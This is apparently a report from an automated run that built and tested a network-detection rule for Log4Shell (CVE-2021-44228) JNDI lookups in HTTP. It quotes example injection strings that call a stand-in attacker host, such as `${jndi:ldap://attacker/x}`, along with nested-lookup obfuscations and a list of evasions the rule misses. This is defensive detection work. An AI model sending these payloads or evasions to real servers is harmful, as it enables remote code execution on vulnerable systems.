# Rule 230 — Log4Shell (CVE-2021-44228) JNDI lookup in HTTP: PARTIAL

Rule path: `rules/230.log4shell_jndi_http.xml`. Detects `${jndi:ldap|ldaps|rmi|dns|iiop|...://}` in the first segment of a cleartext HTTP message (URI, any header, body), plain, URL-encoded or obfuscated with nested lookups: 18/18 public User-Agent and URI-parameter evasion traces and 13/13 crafted variants alert, 0 alerts on 10 benign HTTP traces. PARTIAL because cyberlab was unavailable (no lab traces; crafted pcap used) and one public variant (payload in the HTTP method position) is a DPI gap.

## How the attack works and how the rule detects it
Apache Log4j 2.0-beta9..2.15.0 expands `${jndi:ldap://host/x}` found in any logged text and loads a class from the attacker's server. Attackers put the string in the URI, User-Agent or any header, often URL-encoded or hidden with nested lookups (`${${lower:j}ndi:...}`, `${j${env:X:-}ndi:...}`). Rule 230 is a single-packet signature (THEN, delay 0). Event 1 calls `em_log4shell_jndi(http.p_payload, tcp.payload_len)`: it URL-decodes the message twice, lower-cases it, resolves the innermost lookups from the right (`${lower:x}`, `${upper:x}`, `${...:-x}`) and then looks for `${jndi:<scheme>://`. Event 2 `(ip.src != ip.dst)` only adds the addresses to the alert. The scan is bounded by `tcp.payload_len` (max 8192 bytes) and returns early when the message holds neither `$` nor `%`.

## How the attack works and how the rule detects it (added on 2026-11-27, after the run)

_Added for [#62](https://github.com/montimage-projects/security-rule-generator/issues/62), after the run: written from the rule files and this report, with sources limited to those already recorded in the repository. Each rule file gained a matching `Attack:` / `Signal:` / `Sources:` header comment; no rule logic changed._

### Rule 230 — Log4Shell (CVE-2021-44228) JNDI lookup in HTTP

**Attack.** The attacker sends a request in which a field the server logs (URI query, User-Agent or another header, the body) holds a Log4j lookup such as `${jndi:ldap://attacker/x}`. A vulnerable log4j-core (2.0-beta9 to 2.15.0) expands the lookup when it logs the string, connects to the attacker's LDAP or RMI server and loads and runs the class it returns. Attackers hide the word `jndi` with nested lookups that Log4j itself resolves (`${::-j}`, `${lower:J}`, `${env:X:-}`) and with percent-encoding, so a fixed string match misses them.

**Signal.** In an HTTP message that MMT-DPI classifies as HTTP (`http.p_payload`, first 8192 bytes of the segment): `${jndi:` followed by a scheme and `://` (ldap, ldaps, rmi, dns, iiop, corba, nis, http, https), after two rounds of percent-decoding, lower-casing and resolving the obfuscating lookups. It is distinctive because ordinary HTTP carries no JNDI lookup to a remote naming service; `${date:..}`, `${env:HOME:-x}`, a local `${jndi:java:comp/env}` or plain "jndi:ldap" text do not match (crafted benign flows: 0 alerts). The rule does not check direction: the attack travels client to server, but a server response that echoes the lookup would match too.

**Rule logic.** A single-packet ATTACK property, `THEN` with delay 0 ms. Event 1 is `#em_log4shell_jndi(http.p_payload, tcp.payload_len) == 1`: if the message holds a `$` or a `%`, it copies up to 8192 bytes, URL-decodes twice, lower-cases, then works from the last `${` backwards: a lookup whose content is `jndi:<scheme>://` alerts, `${lower:x}`, `${upper:x}` and `${...:-x}` are replaced by x, and any other or unclosed lookup is neutralised. There is no base64 decoding. Event 2 `(ip.src != ip.dst)` adds the addresses; the alert also prints the whole HTTP payload. The rule and the report agree.

**Look-alikes.** Documentation or a blog page sent in clear HTTP that quotes `${jndi:ldap://` would alert (report, not tested). Ten benign HTTP pcaps (repo traffic with other web attacks, plus the crafted benign twin) gave 0 alerts.

**Evasions.** Missed (report): the lookup inside a base64 `Authorization: Basic` value (9 public pcaps), a lookup in the HTTP method token, which MMT-DPI does not classify as HTTP (9 public pcaps), a lookup in a later TCP segment than the first, TLS, and other protocols that carry Log4Shell (SMTP, syslog, LDAP). Unusual constructs such as `${date:...}` inside `jndi` are not guaranteed. All 18 public User-Agent and URI evasion pcaps (EV0–EV8) and 13 crafted variants alerted.

**Sources.**
- Attack: https://www.cve.org/CVERecord?id=CVE-2021-44228 — CVE record: attacker-controlled log text makes Log4j load code from LDAP and other JNDI endpoints.
- Attack: https://logging.apache.org/log4j/2.x/security.html — Apache Log4j security page with the affected and fixed versions.
- Attack: https://github.com/nhnghia/log4shell-pcaps — public pcaps of each carrier field and evasion form (EV0–EV8) the attack uses.
- Detection: none found — searched: the run's report and research, landing-page/data/attack-references.json

**References.** Added on 2026-11-27 for #51, after the run: ids taken only from this bundle's files and `landing-page/data/attack-references.json`, without a web search.
- ATT&CK: T1190 https://attack.mitre.org/techniques/T1190/ — Exploit Public-Facing Application
- CVE: CVE-2021-44228 https://nvd.nist.gov/vuln/detail/CVE-2021-44228 — JNDI features of Apache Log4j 2 do not protect against attacker-controlled LDAP and other JNDI endpoints, so an attacker who controls a logged string can run code


## Checks
| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| DPI declared | `dpi_lookup.py check http.p_payload tcp.payload_len ip.src ip.dst` | 4/4 found (`http.header` is not usable: "Data type has not implemented yet") | PASS |
| DPI extracted | `probe_attrs.sh ldap-user-agent-ev0.pcap http.p_payload tcp.payload_len ...` | http.p_payload 30 pkts (10 requests x 3), tcp.payload_len 224; on `ldap-http-method-ev0.pcap` the request packet (frame 4) yields no http.p_payload (27 = the 9 class downloads only) | PASS (GAP for method-position variant) |
| Compile (-Werror) + lint | `test_rule.sh` | built, no warning | PASS |
| Runtime | `test_rule.sh` incl. `--valgrind` (`compare/final-valgrind.txt`, valgrind `--error-exitcode=99 --leak-check=no`) | exit 0 on every pcap, no memory error | PASS (leaks not checked) |
| Detection | 18 public traces + repo trace + crafted pcap | see per-trace table | PASS for in-scope variants |
| False positives | 9 repo HTTP pcaps + crafted benign twin (9 flows incl. `${date:..}`, `${env:HOME:-x}`, `${jndi:java:comp/env}`, `jndi:ldap` text) | 0 alerts each | PASS |
| Regression | `regression.sh` vs baseline (0 failing of 36) | 1 new name, `77.log4shel_ldap_uri_params_ev0_1request`, ids = 230 only: true detection, registered; final 0 failing of 38 | PASS |
| `check/` registration | `add_check.sh` -> `make _check.<name>` | `=> OK` for `230.log4shell_jndi_http`, `230.log4shell_jndi_http_crafted`, and the 77 pcap; the benign pcap has no 230 alert so it cannot be registered (kept in `check/lab/.../out/`) | PASS |
| Existing-rule search | Step 2 + re-check | 2 found (77 compared, 222 related, not compared) | — |
| External traces | `compare/new.txt` | 37 attack traces (36 public + 1 repo): 19 alert; 18 miss (all `http-method` and `basic-auth`, explained in Limits) | NOTE (misses: ldap-http-method-ev0..8, ldap-basic-auth-ev0..8) |
| Lab traces (cyberlab) | `cyberlab doctor` | "Docker daemon is not reachable" -> UNTESTED, replaced by crafted | UNTESTED |
| Iterations | `test_rule.sh` | 1/5 (passed first run) | — |

## Results per trace
sha256 shown as first 12 hex (full values in `$WORK/ext/sha.txt` and `compare/`).
| Trace | Kind | Provenance | Role | Expected | New rule 230 | Rule 77 |
|---|---|---|---|---|---|---|
| `check/pcap/230.log4shell_jndi_http_crafted.pcap` (13 flows) | generated | crafted (`check/lab/230.log4shell_jndi_http/gen.py`), sha256 22dc9fa54798 | attack V1 plain/hdr/URI/body, V2 (enc, double-enc), V4 nesting, V5 rmi/dns/ldaps | 13 | 13 | 0 |
| `check/lab/230.log4shell_jndi_http/out/benign_crafted.pcap` (9 flows) | generated | crafted (same gen.py), sha256 1583fc7064f8 | benign HTTP | 0 | 0 | 0 |
| `check/pcap/230.log4shell_jndi_http.pcap` | external (trimmed) | public: nhnghia ldap-user-agent-ev2.pcap filtered to tcp.port==8000, sha256 740172e06ba3 | attack V3+V4 | ≥1 | 1 | 1 |
| `ldap-user-agent-ev0..ev8.pcap` | external | public https://github.com/nhnghia/log4shell-pcaps (ev0 sha256 fc7c10462361; all in sha.txt) | attack V3+V4 (9 evasions) | ≥1 each | 1 each (9/9) | 7/9 (miss ev1, ev6) |
| `ldap-uri-params-ev0..ev8.pcap` | external | public, same repo (ev0 sha256 f328c22f25fa) | attack V2+V4 | ≥1 each | 1 each (9/9) | 7/9 (miss ev1, ev6) |
| `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` | external | repo, sha256 a8e400806a33 | attack V2+V4 | ≥1 | 1 | 1 |
| `ldap-http-method-ev0..ev8.pcap` | external | public, same repo (ev0 sha256 655a3e01268b) | attack I4 (payload in method position) | ≥1 | 0 (all 9) | 0 |
| `ldap-basic-auth-ev0..ev8.pcap` | external | public, same repo (ev0 sha256 8878288f65e9) | attack I5 (base64 Authorization) | ≥1 | 0 (all 9), expected | 0 |
| `http_1flow_p30`, `http_mal`, `15.nikto`, `33.trojan`, `34.35.36.user_agent`, `19.SQLI`, `12.uri_invalid`, `29.http_0.9`, `10.http.port` (`check/pcap/`) | external | repo | benign for Log4Shell (HTTP; some hold other attacks) | 0 | 0 each | 0 each |

## Comparison with existing rules
- `rules/77.log4shell_attack.xml` (found in Step 2; same indicator): compares `http.uri` OR `http.user_agent` (event needs both attributes extracted) against 16 fixed lower-cased strings after URL-decoding and removing spaces. Misses: evasion ev1 (`${${::-j}ndi:ldap://`: only the `rmi` form is in its list), ev6 (the signature `${j${env:DOESNOTEXIST:-}ndi:ldap://` contains upper-case letters while the text is lower-cased, so it can never match), the plain `${jndi:ldap://` form, other headers and body (0/13 on the crafted pcap). Verdict: **new rule adds coverage** (7/9 -> 9/9 on both public sets, 0 -> 13/13 on crafted). Rule 77 detects nothing that 230 misses on these traces; the user may want to retire or narrow 77 after review (not done here, rule 77 unchanged). Its description cites CVE-2021-44832 rather than -44228.
- `rules/222.detect_patient_data_injection.xml`: DICOM, same `${jndi` substring, different protocol: related, not compared.
- Snort/Suricata/ET Open: not searched (no rule text on hand).

## Artifacts
- Rule: `rules/230.log4shell_jndi_http.xml`
- Test: `check/pcap/230.log4shell_jndi_http.pcap`, `check/pcap/230.log4shell_jndi_http_crafted.pcap`; `check/expect/230.log4shell_jndi_http.csv`, `check/expect/230.log4shell_jndi_http_crafted.csv`; modified `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv` (adds the 230 alert line; other lines unchanged)
- Comparison runs: `$WORK/compare/` (`new.txt`, `existing-77.txt`, `final-valgrind.txt`)
- Lab (crafted only): `check/lab/230.log4shell_jndi_http/` (`gen.py`, `out/benign_crafted.pcap`)
- DPI request: `docs/dpi-requests/230.log4shell_jndi_http.md`, issue NOT FILED (unattended, `Issue: no`)
- PR: not opened (unattended, `PR: no`)

## Sources
- https://www.cve.org/CVERecord?id=CVE-2021-44228 (fetch_intel.py output in `$WORK/intel.txt`); https://logging.apache.org/log4j/2.x/security.html
- https://github.com/nhnghia/log4shell-pcaps (public pcaps and evasion table)

## Limits and assumptions
- cyberlab unavailable (Docker daemon not reachable): no lab capture. Attack variants V1, V2 (double), V5 and the benign twin are `crafted`; real server framing, packing and timing are UNTESTED (the rule is a single-packet signature, so timing/window do not apply, but segmentation behaviour of real stacks is only seen on the public traces).
- Not detected, by design or DPI limit: TLS; payload in a later TCP segment than the first (headers split across segments or a body in a second segment); base64 in Basic Authorization (ldap-basic-auth, 9 traces, would need base64 decoding); payload in the HTTP method position (ldap-http-method, 9 traces): MMT-DPI does not classify that request as HTTP (and tshark does not either), recorded as a GAP in `docs/dpi-requests/230.log4shell_jndi_http.md`, not filed; other protocols carrying Log4Shell (SMTP, syslog, LDAP, ...).
- A request on a non-standard port that MMT-DPI classifies as HTTP is covered; a port the DPI does not classify is not.
- Assumptions (ASSUMED in brief): intent ATTACK, no threshold, HTTP only, 8192-byte inspection cap; schemes accepted after `jndi:` are ldap, ldaps, rmi, dns, iiop, corba, nis, http, https. Only evasions in the public table plus those in the crafted set were tested; unusual constructs (e.g. `${::-}` chains inside the scheme with `}` in the content, `${date:...}` inside `jndi`) are not guaranteed. A lookup `${jndi:ldap://` inside documentation text would alert.
- Alerts print the whole `http.p_payload` (event 1 attribute), so an alert can be large (up to the HTTP message). Accepted for this version.
- The 18 misses on `compare/new.txt` come from the two out-of-scope groups above, not from a rule bug; they are never counted as passes.
- Valgrind ran with `--leak-check=no`; the rule frees its buffer on every path by inspection only.

## Decision
Review and merge rule 230 (files listed under Artifacts; no PR was opened, no issue filed). Decide whether to keep rule 77: rule 230 detects everything 77 detects on the tested traces and more. Decide whether to file the DPI request for method-position requests (low priority, edge case). Status stays PARTIAL until lab-captured traces (cyberlab with Docker) confirm detection on a real vulnerable server.

## Archive
Bundle: `/out/work/examples/2026-11-25-log4shell-jndi-http/` (default dest $WORK because the invocation directory is inside the checkout). No `examples/README.md` Runs table exists, so no row was added.
